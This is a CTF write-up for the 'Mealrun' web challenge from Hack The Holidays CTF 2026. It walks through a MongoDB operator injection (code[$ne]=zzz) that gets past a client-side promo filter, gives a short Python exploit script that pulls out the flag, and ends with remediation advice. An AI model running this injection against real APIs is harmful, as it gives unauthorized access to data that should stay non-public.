---
title: "Hack The Holidays CTF 2026: Mealrun (Web, NoSQL Injection)"
description: "Internal promo codes that only the browser bothered to hide."
date: 2026-12-28 20:30:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, nosql-injection, mongodb]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / NoSQL injection + client-side filtering |
| **Difficulty** | Medium (150 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{8738a3f0320d4fe9a17372813f392272}` |
| **Solved By** | **0xR3v3ng3r** |

---

### MongoDB operator injection, past a client-side filter

**Overview.** Mealrun is a local food-delivery app with a promo-code field. A "promo code" implies a database lookup on a value we supply, a candidate for injection (SQL or NoSQL) and for leaking non-public codes.

**Reconnaissance.** Reading the cart JavaScript (`checkout.js`), we see how the promo code is checked:

```js
const res = await fetch('/api/promo?code=' + encodeURIComponent(code));
const promos = (await res.json()).filter(p => p.scope === "public");  // CLIENT-SIDE filter
```

![The front-end logic](/assets/img/posts/hack-the-holidays-2026/mealrun/fig1_front.png){: .shadow .rounded-10 }

Two decisive observations: the API `GET /api/promo?code=...` returns a list, and the `scope === "public"` filter is applied client-side, so it is the browser that discards non-public promos. The server returns everything that matches, including any internal promos. In other words, if I talk directly to the API (bypassing the front end), I also get what the UI hides.

**The vulnerability: NoSQL operator injection.** The `code` parameter is inserted as-is into a MongoDB query like `db.promos.find({ code: <code> })`. With a body/query parser that accepts arrays and objects (very common in Node/Express), we can turn `code` into a Mongo operator object from the query string:

```
/api/promo?code[$ne]=zzz      ->   db.promos.find({ code: { $ne: "zzz" } })
```

`$ne` means "not equal". `code != "zzz"` is true for every promo, so the query returns the entire collection, client filter bypassed (we hit the API directly). This is a NoSQL injection (CWE-943).

**Exploitation.** We query the API with the injected operator:

```
GET /api/promo?code[$ne]=zzz
```

The response lists all promos, including an internal one (`scope` not `public`), for example `MR-SETTLE-OPS`, which carries a sensitive `ledgerKey` field holding the flag.

![NoSQL injection -> internal promo](/assets/img/posts/hack-the-holidays-2026/mealrun/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{8738a3f0320d4fe9a17372813f392272}`

### Final exploit (A to Z)

`exploit.py` sends `GET /api/promo?code[$ne]=zzz`, parses the full promo list and extracts the flag from the internal promo (`ledgerKey` field).

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Mealrun" (Hack The Holiday's 2026, MEDIUM, 150 pts)
----------------------------------------------------------------------------
Livraison de repas. La recherche de code promo appelle :
   GET /api/promo?code=<X>
Le FRONT ne garde que les promos dont scope==="public", mais l'API renvoie
TOUT ce qui matche. Le backend passe `code` directement dans une requete
Mongo -> injection d'operateur NoSQL : code[$ne]=zzz matche TOUS les promos,
y compris un promo INTERNE dont le champ ledgerKey contient le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, json, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"

def main():
    # Injection d'operateur NoSQL : code[$ne]=zzz  ->  "code != 'zzz'"  (tout)
    r = requests.get(BASE + "/api/promo", params={"code[$ne]": "zzz"}, timeout=20)
    print("[*] /api/promo?code[$ne]=zzz ->", r.status_code)
    try:
        data = r.json()
    except Exception:
        print(r.text[:500]); return
    blob = json.dumps(data, indent=2)
    print(blob[:1500])

    # le flag est dans un promo interne (scope != public), champ ledgerKey
    m = re.search(r"WEBVERSE\{[^}]+\}", blob)
    print("\n[+] FLAG :", m.group(0) if m else "(chercher le promo interne / ledgerKey)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The front end fetches promos via `/api/promo?code=...` then filters client-side on `scope === "public"`. Talking directly to the API already bypasses that filter, and the `code` parameter is injectable: sending `code[$ne]=zzz` makes it the Mongo operator `{ $ne: "zzz" }`, which matches every promo. The response then includes an internal promo whose `ledgerKey` field contains the flag.

**The logic behind the challenge.** Two faults combine. First, a security control placed client-side: filtering sensitive data in the browser protects nothing, because the attacker talks directly to the API, the golden rule being "never trust the client". Second, a NoSQL injection (CWE-943) made possible because the `code` value from the query string is inserted into the Mongo query with no typing or validation: a permissive parser lets the attacker promote a string into an operator object (`$ne`, `$gt`, `$regex`). The result is a massive data leak (here internal promos and their keys). The secret was moreover placed in a data field returned by the API, making it trivially exfiltrable as soon as the query leaks.

**How to fix it.** First, apply filtering server-side: the API must never return non-public promos to an anonymous client, the `scope === "public"` must be a clause of the server query, not a browser filter. Then guard against NoSQL injection: validate and type inputs (force `code` to be a string, reject objects/arrays), use options such as `mongo-sanitize` that strip keys starting with `$`, and build queries with strictly scalar values. Finally, do not store a secret (`ledgerKey`/flag) in a business document exposed by a search API: secrets must live in separate storage, never serialized into a public response.

---

*Challenge solved by **0xR3v3ng3r***
